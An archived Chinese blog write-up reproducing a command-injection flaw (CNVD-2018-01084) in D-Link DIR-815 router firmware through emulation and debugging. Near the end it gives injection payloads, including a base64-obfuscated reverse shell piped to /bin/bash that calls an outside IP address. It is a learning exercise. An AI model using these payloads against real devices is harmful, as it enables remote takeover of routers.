---
title: CNVD-2018-01084 命令注入漏洞
author: zer00ne
blog_name: Hexo
blog_url: https://khighl.github.io/
source_url: https://khighl.github.io/2025/06/16/CNVD-2018-01084%20%E5%91%BD%E4%BB%A4%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E
published_at: '2025-06-15'
archived_at: '2027-01-01'
category: 01-web-security
tags: []
summary: 'CNVD-2018-01084 命令注入漏洞复现| 0 | 前言第一次摸到命令注入漏洞,和CNVD-2013-11625有着相似的模式,过程非常轻松,已经学会了一点点逆向偷跑的小技巧 全程看着winmt大哥的记录复现的 官方报告:
  D-Link DIR 615/645/815 service.cgi远程命令执行漏洞 固...'
license: 版权归原作者所有
content_hash: sha256:1f4cc7ebed9f9dcaf3817e2c18b9008faeb9580c9c1eb069034a2ede3560b7be
---

> **原文标题**：CNVD-2018-01084 命令注入漏洞
> **作者 / 博客**：zer00ne（[Hexo](https://khighl.github.io/)）
> **原文链接**：<https://khighl.github.io/2025/06/16/CNVD-2018-01084%20%E5%91%BD%E4%BB%A4%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E>
> **发布日期**：2025-06-15 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# CNVD-2018-01084 命令注入漏洞复现

## | 0 | 前言

第一次摸到命令注入漏洞,和CNVD-2013-11625有着相似的模式,过程非常轻松,已经学会了一点点逆向偷跑的小技巧

全程看着winmt大哥的记录复现的

官方报告: [D-Link DIR 615/645/815 service.cgi远程命令执行漏洞](https://www.cnvd.org.cn/flaw/show/CNVD-2018-01084)

固件获取: [固件下载](https://legacyfiles.us.dlink.com/DIR-815/REVA/FIRMWARE/)

## | 1 | 前期准备

仍然使用binwlak解包,目前还没遇到过加密的固件包,不过估计快了

```shell
binwalk -e --preserve-symlinks DIR-815\ FW\ 1.01b14_1.01b14.bin
```

![1750038811468](./images/01.webp)

## | 2 | 文件逆向

![1750038934494](./images/02.webp)

进入main函数,仍然是根据argv进入不同的函数对报文进行处理,根据官方漏洞报告,找到servicecgi_main

请求处理如下,当请求方式为POST或GET时,程序不会报错,且POST时v2=0x400;GET时v2=0x40

![1750039126448](./images/03.webp)

处理完请求方式后,进入cgibin_parse_request((int)sub_40A63C, 0, v2),这个函数我已经在CNVD-2013-11625复现中实现了

![1750039400328](./images/04.webp)

先对URI变量使用?分割,然后将后半段使用=与&继续分割

![1750039441853](./images/05.webp)

最后数据被存储在堆中,堆指针被留在栈上(这是个重点)

![1750039521609](./images/06.webp)

然后调用sub_40A1C0,以硬编码的字符串为参数,在这里可以猜测是对刚刚处理好的URI进行比较

但具体比较的是哪段很难通过静态分析看出来

![1750039624082](./images/07.webp)

然后根据URI的不同,将v12赋值为不同的格式化字符串,最后调用lxmldbc_system

![1750039700927](./images/08.webp)

很明显的漏洞注入,没有任何参数的过滤(除了&因为分割原因被过滤)

现在的问题是lxmldbc_system的参数我们不好观察(使用的栈上的数据,但是栈具体是什么样子我们不好看出来)

这时候就要使用动态调试了

## | 3 | 动态调试

运行以下shell脚本

```shell
#/bin/sh
INPUT="0000000000"
echo $INPUT | qemu-mipsel -L . \
    -g 1234 \
    -0 "service.cgi" \
    -E REQUEST_URI="aaa?bbb;ccc" \
    -E REQUEST_METHOD="POST" \
    -E CONTENT_LENGTH=10 \
    -E CONTENT_TYPE="application/x-www-form-urlencoded" \
    ./htdocs/cgibin
```

然后在另一个shell中使用gdb连接1234端口

### 分析sub_40A1C0的功能

我们将断点打在strcmp函数上,观察哪部分URI被用来和硬编码的字符串进行比较

![1750040218492](./images/09.webp)

可以看到,bbb段被用来和EVENT进行比较,确定由?和=中间的字段决定格式化字符串的模式

我们将脚本中的URI变量修改为aaa?EVENT=ccc

### 对lxmldbc_system参数的调试

我们同样将断点下在lxmldbc_system上,观察参数

![1750040448948](./images/10.webp)

可以看到ccc被格式化进入了字符串

最后把断点下在system函数上,最终确定命令是可控的

![1750040624056](./images/11.webp)

## 命令注入分析

我们可以使用多种分割符号对system命令进行分割,这样可以处理掉无意义的字符串

最简单的分隔符就是;

此时我们将URI设置为-E REQUEST_URI=”aaa?EVENT=;echo hacking!!!;” \

再次调试,在system处发现

![1750040921155](./images/12.webp)

可以看到屏幕上成功被打印出

![1750040955496](./images/13.webp)

说明我们命令注入成功!

当然如果想扩大利用,我们可以弹一个shell到其他端口

因为&被过滤了,我们可以通过base64加密解密+|使用来间接注入反弹shell命令

将URI修改为-E REQUEST_URI=”aaa?EVENT=;echo YmFzaCAtaSA+JiAvZGV2L3RjcC8xMTcuNjguMTAuOTYvMzY4ODEgMD4mMQ== | base64 -d | /bin/bash;”

将base64编码的反弹shell命令进行base64解密,再通过传入/bin/bash执行,成功弹出shell

![1750041407205](./images/14.webp)
